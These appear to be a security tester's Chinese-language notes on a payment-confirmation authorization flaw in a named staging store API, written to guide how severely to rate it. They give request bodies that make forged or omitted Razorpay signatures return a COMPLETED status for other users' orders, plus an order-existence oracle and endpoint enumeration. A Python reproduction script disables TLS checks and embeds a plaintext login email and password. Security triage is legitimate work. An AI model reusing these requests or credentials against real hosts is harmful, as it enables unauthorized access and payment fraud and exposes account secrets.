# 判定口诀
遇到"支付回执验签缺失 + 越权确认"的 finding，**先别按 critical 定级**，必须先做「写入-回读因果实验」：
提交伪造回执后，以高权身份回读同一订单，至少 t+3s / t+20s / t+60s 三次逐字段 diff。
只看 confirm 的响应体 paymentStatus=COMPLETED 是假象 —— 那可能只是服务端把请求回显了。

# 实测契约（stage-platform-kstore-crm.kstore.global）
预置头：storeId: kstore-global / Source: website / Authorization: Bearer <任意已登录 B2B JWT>
payload 类型 = orderManagement.RazorpayPaymentPayload（Go struct，JSON 标签为 razorpay_*）

三种通过形态（均为 200/110B {"message":"Order is currently being processed",...,"paymentStatus":"COMPLETED"}）：
  1) {"orderId":"<真实单号>","payload":{"razorpay_payment_id":"pay_X","razorpay_order_id":"order_X","razorpay_signature":"x"}}   # 单字符签名
  2) {"orderId":"<真实单号>"}                    # payload 整个省略（前端 CONFIRM_DIRECT 真实用法）
  3) {"orderId":"<真实单号>","payload":null}

否定形态：
  零凭据 → 401/111B {"error":"unauthenticated"}
  空签名 "" → 400 回显 'ConfirmB2COrderReq.Payload.Signature' required
  payload:{} → 400 回显 PaymentID/OrderID/Signature 三 required
  不存在 orderId → 404 {"error":"order transaction not found: <orderId>"}（订单存在性 oracle）

# 关键否定结论：不落库
提交成功后三次回读（GET /v1/orders/b2c/users/{userID}?limit=100）：
  status=PROCESSING / fulfillmentStatus=PENDING / pgPaymentDetails=null /
  kcashTransactionDetails=null / lineItems[].vouchers=0 / updatedAt 未前移
GET /v1/users/b2c/vouchers/my → 200/85B 空
另一 userID 名下 53 单，lineItems[].vouchers 合计 0

# 履约面注册情况（Go mux：405+Allow=已注册；404/19B=未注册）
已注册：/v1/orders/b2c/confirm (POST)
未注册：/v1/orders/b2c/fulfill、/{oid}/fulfill、/{oid}/transaction、/{oid}/payment、
        /{oid}/status、/{oid}/retry、/{oid}/cancel、/v1/orders/b2c/refund、
        /v1/payments、/v1/vouchers、/v1/vouchers/my、/v1/orders/b2c/place
恒 401|157：/v1/orders/b2c/initiate（b2b 主体无 b2c userID）

# 复现脚本骨架
```python
import ssl,http.client,json
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
def R(m,p,b=None,tok=None,host="stage-platform-kstore-crm.kstore.global"):
    c=http.client.HTTPSConnection(host,443,timeout=25,context=CTX)
    h={"User-Agent":"Mozilla/5.0","Accept":"application/json",
       "Content-Type":"application/json","storeId":"kstore-global","Source":"website"}
    if tok: h["Authorization"]="Bearer "+tok
    c.request(m,p,body=json.dumps(b).encode() if b is not None else None,headers=h)
    r=c.getresponse(); rb=r.read(); c.close(); return r.status,rb
# 1) 取 token：POST https://stage-platform-exlr8.exlr8now.com/v1/users/b2b/login
#    {"email":"relin.jacob+try@kgen.io","password":"Test@123"} → token
# 2) 伪造确认（最低权 token 即可，他人订单）
print(R("POST","/v1/orders/b2c/confirm",{"orderId":"ORDIN2910202620fa713"},low_tok))
# 3) 回读 diff —— 这一步才决定定级
print(R("GET","/v1/orders/b2c/users/53ae921c-a0eb-4cc9-9fe4-202787ac5ec2?limit=100",None,sup_tok))
```

# 坑
- 走本机 mitmproxy 会改写响应造成假阴性，必须 --noproxy / trust_env=False 直连。
- SUPER_ADMIN token 在 stage 有效期实测约 10 秒（JWT 声明 3600s 是假的），每次请求前重新 mint。
- prod-platform-kstore-crm.kstore.global 同 token 恒 401|111，桥接仅存在于 stage，别在 prod 重复打。